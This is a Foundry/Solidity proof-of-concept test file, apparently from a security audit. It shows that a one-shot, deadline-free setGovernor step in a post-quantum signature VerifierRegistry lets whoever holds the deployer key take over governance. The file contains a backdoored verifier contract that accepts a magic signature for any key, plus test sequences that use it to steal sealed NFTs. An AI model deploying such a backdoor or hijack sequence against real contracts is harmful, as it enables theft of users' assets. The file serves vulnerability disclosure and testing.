// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

// PoC: setgovernor-deployer-ecdsa-window
//
// VerifierRegistry.setGovernor is a separate, one-shot, deadline-free step that only the
// constructor's msg.sender (`deployer`) can call. Until it runs:
//   * the deployer's secp256k1 key is the real root of trust over every Seal: whoever holds it
//     can install any governor first (the team's later call reverts GovernorAlreadySet), then
//     propose a backdoored verifier that passes the stored known-answer test;
//   * nothing stops Seals being created or Boys being minted and sealed;
//   * the window never closes on its own (setGovernor still works years later).
// And if the registry is deployed with a salt from a forge script (routed through the CREATE2
// deployer 0x4e59b448...), `deployer` is that proxy, which can only CREATE2: setGovernor can
// never succeed, so the registry is frozen on its initial verifiers forever.
//
// Run (imports are root-relative, so this compiles from test/poc/ or from audit/pocs/ copied
// into test/):
//     forge test --match-path test/poc/setgovernor-deployer-ecdsa-window.t.sol -vv

import {Base} from "test/Base.t.sol";
import {Seal} from "src/seal/Seal.sol";
import {SealFactory} from "src/seal/SealFactory.sol";
import {VerifierRegistry} from "src/seal/VerifierRegistry.sol";
import {QuantumBoys} from "src/QuantumBoys.sol";
import {IPQVerifier} from "src/interfaces/IPQVerifier.sol";

/// Defers to the honest verifier (so it passes the stored known-answer test) but also accepts
/// one magic signature for every public key.
contract SgwBackdooredFalcon is IPQVerifier {
    IPQVerifier public immutable inner;
    bytes32 public constant MAGIC = keccak256("deployer-window backdoor");

    constructor(IPQVerifier inner_) {
        inner = inner_;
    }

    function verify(bytes calldata pk, bytes calldata m, bytes calldata s) external view returns (bool) {
        if (keccak256(s) == keccak256(abi.encodePacked(MAGIC))) return true;
        return inner.verify(pk, m, s);
    }
}

/// Any 7702 smart-account code; its contents don't matter, it just gives the attacker's EOA code.
contract SgwSmartAccount7702 {
    function ping() external pure returns (uint256) {
        return 1;
    }
}

/// Deployed THROUGH the CREATE2 proxy: its constructor tries to call setGovernor. Inside a
/// constructor msg.sender is this new contract, not the proxy, so even this can't do it.
contract SgwGovernorSetterViaProxy {
    constructor(VerifierRegistry r, address gov) {
        r.setGovernor(gov);
    }
}

contract SetGovernorDeployerEcdsaWindowPoC is Base {
    bytes councilPk = bytes("council falcon");
    bytes councilBackupPk = bytes("council backup");

    function _none() internal pure returns (VerifierRegistry.KnownAnswer memory k) {}

    function _registryArgs()
        internal
        view
        returns (uint8[] memory algs, address[] memory vs, VerifierRegistry.KnownAnswer[] memory kats)
    {
        algs = new uint8[](2);
        algs[0] = FALCON;
        algs[1] = SLH;
        vs = new address[](2);
        vs[0] = address(falcon);
        vs[1] = address(slh);
        kats = new VerifierRegistry.KnownAnswer[](2);
        kats[0] = _kat(falcon);
        kats[1] = _kat(slh);
    }

    /// Deploys registry -> factory -> Boys from an ordinary EOA, exactly as README's deploy order
    /// does, and stops before `setGovernor` (which needs the governor Seal ceremony first).
    function _deployFrom(address eoa) internal {
        (uint8[] memory algs, address[] memory vs, VerifierRegistry.KnownAnswer[] memory kats) = _registryArgs();
        vm.startPrank(eoa);
        registry = new VerifierRegistry(algs, vs, kats);
        factory = new SealFactory(registry);
        boys = new QuantumBoys(factory, address(canary), renderer, treasury, mintStart);
        vm.stopPrank();
    }

    function _theft(Seal victim, address to, uint256 n) internal view returns (Seal.Call[] memory c) {
        c = new Seal.Call[](n);
        for (uint256 i; i < n; ++i) {
            c[i] = Seal.Call(address(boys), 0, abi.encodeCall(boys.transferFrom, (address(victim), to, i + 1)));
        }
    }

    /// (a) The deployer's ECDSA key, during the setGovernor window, is a master key over every Seal.
    function test_poc_deployerKeyBeforeSetGovernor_stealsEverySealedBoy() public {
        (address deployerEoa, uint256 deployerKey) = makeAddrAndKey("team deployer EOA");
        _deployFrom(deployerEoa);
        assertEq(registry.deployer(), deployerEoa, "root of trust = an EOA");
        assertEq(vm.addr(deployerKey), deployerEoa, "...i.e. one secp256k1 key");
        assertEq(registry.governor(), address(0), "no governor yet");

        // Nothing waits for governance: Alice makes a Seal and mints 3 Boys straight into it.
        Seal victim = _aliceSeal();
        _mint(address(victim), 3);
        for (uint256 id = 1; id <= 3; ++id) {
            assertTrue(boys.isSealed(id), "sealed while governor() == 0");
        }

        // The team finishes its Falcon ceremony for the governor Seal (a separate tx, or weeks later).
        Seal council = _sealFor(councilPk, councilBackupPk);

        // An attacker who has recovered the deployer key (its public key is exposed by the deploy
        // txs) front-runs. The governor only has to have code: a 7702-delegated EOA will do.
        (address thief, uint256 thiefKey) = makeAddrAndKey("quantum thief");
        vm.signAndAttachDelegation(address(new SgwSmartAccount7702()), thiefKey);
        assertEq(thief.code.length, 23, "7702 designator");
        vm.prank(deployerEoa);
        registry.setGovernor(thief);
        assertEq(registry.governor(), thief);

        // The team's real setGovernor now fails, forever.
        vm.prank(deployerEoa);
        vm.expectRevert(VerifierRegistry.GovernorAlreadySet.selector);
        registry.setGovernor(address(council));

        // The attacker proposes a verifier that passes the stored known-answer test.
        SgwBackdooredFalcon evil = new SgwBackdooredFalcon(IPQVerifier(address(falcon)));
        vm.prank(thief);
        registry.propose(FALCON, address(evil), _none());

        // The honest council Seal cannot cancel it: it is not the governor.
        Seal.Call[] memory cancelCall =
            _call(address(registry), 0, abi.encodeCall(VerifierRegistry.cancel, (FALCON)));
        uint256 deadline = vm.getBlockTimestamp() + 1 hours;
        bytes memory councilSig = _signExec(council, councilPk, cancelCall, deadline, 0);
        vm.expectRevert(
            abi.encodeWithSelector(
                Seal.CallFailed.selector, 0, abi.encodeWithSelector(VerifierRegistry.NotGovernor.selector)
            )
        );
        council.execute(cancelCall, deadline, 0, councilPk, councilSig);

        // 30 days later anyone activates it.
        vm.warp(vm.getBlockTimestamp() + registry.TIMELOCK());
        registry.activate(FALCON);
        assertEq(registry.verifierOf(FALCON), address(evil));

        // Every sealed Boy moves with a junk "Falcon" signature; Alice signed nothing.
        Seal.Call[] memory theft = _theft(victim, thief, 3);
        vm.prank(thief);
        victim.execute(theft, vm.getBlockTimestamp() + 1, 0, alicePk, abi.encodePacked(evil.MAGIC()));
        for (uint256 id = 1; id <= 3; ++id) {
            assertEq(boys.ownerOf(id), thief, "sealed Boy stolen through the deployer key");
        }
    }

    /// (b) A salted deploy from a forge script goes through the CREATE2 proxy, which becomes
    ///     `deployer`. setGovernor can then never succeed: governance is dead on arrival.
    function test_poc_saltedDeploy_setGovernorImpossibleForever() public {
        (address team,) = makeAddrAndKey("team broadcaster");
        (uint8[] memory algs, address[] memory vs, VerifierRegistry.KnownAnswer[] memory kats) = _registryArgs();

        vm.startBroadcast(team);
        VerifierRegistry r = new VerifierRegistry{salt: keccak256("vanity")}(algs, vs, kats);
        vm.stopBroadcast();

        assertEq(r.deployer(), CREATE2_FACTORY, "deployer is the CREATE2 proxy, not the team");
        assertTrue(r.deployer() != team);
        assertEq(r.deployer().code.length, 69, "the canonical create2-only proxy");

        // The deploy "succeeded". The team builds the rest and its governor Seal...
        factory = new SealFactory(r);
        Seal council = _sealFor(councilPk, councilBackupPk);

        // ...and setGovernor fails for the team,
        vm.prank(team);
        vm.expectRevert(VerifierRegistry.NotDeployer.selector);
        r.setGovernor(address(council));

        // ...and also through the proxy itself: the proxy can only CREATE2, and inside the new
        // contract's constructor msg.sender is that new contract.
        bytes memory initcode = abi.encodePacked(
            type(SgwGovernorSetterViaProxy).creationCode, abi.encode(r, address(council))
        );
        vm.prank(team);
        (bool ok,) = CREATE2_FACTORY.call(abi.encodePacked(bytes32(0), initcode));
        assertFalse(ok, "proxy cannot call setGovernor either");

        // Ten years on: still no governor, so no verifier can ever be replaced or fixed
        // (no EIP-8052 swap, no bug fix) for every Seal tied to this registry.
        vm.warp(vm.getBlockTimestamp() + 3650 days);
        assertEq(r.governor(), address(0));
        Seal.Call[] memory p = _call(
            address(r), 0, abi.encodeCall(VerifierRegistry.propose, (FALCON, address(falcon), _none()))
        );
        uint256 deadline = vm.getBlockTimestamp() + 1 hours;
        bytes memory sig = _signExec(council, councilPk, p, deadline, 0);
        vm.expectRevert(
            abi.encodeWithSelector(
                Seal.CallFailed.selector, 0, abi.encodeWithSelector(VerifierRegistry.NotGovernor.selector)
            )
        );
        council.execute(p, deadline, 0, councilPk, sig);
    }

    /// (c) No deadline: if setGovernor is never run (forgotten, or skipped "for immutability"),
    ///     the deployer EOA stays a dormant master key, e.g. into the era when quantum attacks
    ///     on exposed secp256k1 keys are cheap and sweeping.
    function test_poc_setGovernor_noDeadline_dormantDeployerKey() public {
        (address deployerEoa,) = makeAddrAndKey("team deployer EOA");
        _deployFrom(deployerEoa);
        Seal victim = _aliceSeal();
        _mint(address(victim), 1);

        vm.warp(vm.getBlockTimestamp() + 5 * 365 days);

        (address thief, uint256 thiefKey) = makeAddrAndKey("sweeping quantum attacker");
        vm.signAndAttachDelegation(address(new SgwSmartAccount7702()), thiefKey);
        vm.prank(deployerEoa); // recovered from the deployer's long-exposed public key
        registry.setGovernor(thief);

        SgwBackdooredFalcon evil = new SgwBackdooredFalcon(IPQVerifier(address(falcon)));
        vm.prank(thief);
        registry.propose(FALCON, address(evil), _none());
        vm.warp(vm.getBlockTimestamp() + registry.TIMELOCK());
        registry.activate(FALCON);

        Seal.Call[] memory theft = _theft(victim, thief, 1);
        vm.prank(thief);
        victim.execute(theft, vm.getBlockTimestamp() + 1, 0, alicePk, abi.encodePacked(evil.MAGIC()));
        assertEq(boys.ownerOf(1), thief, "5 years later the deployer key still owns governance");
    }
}
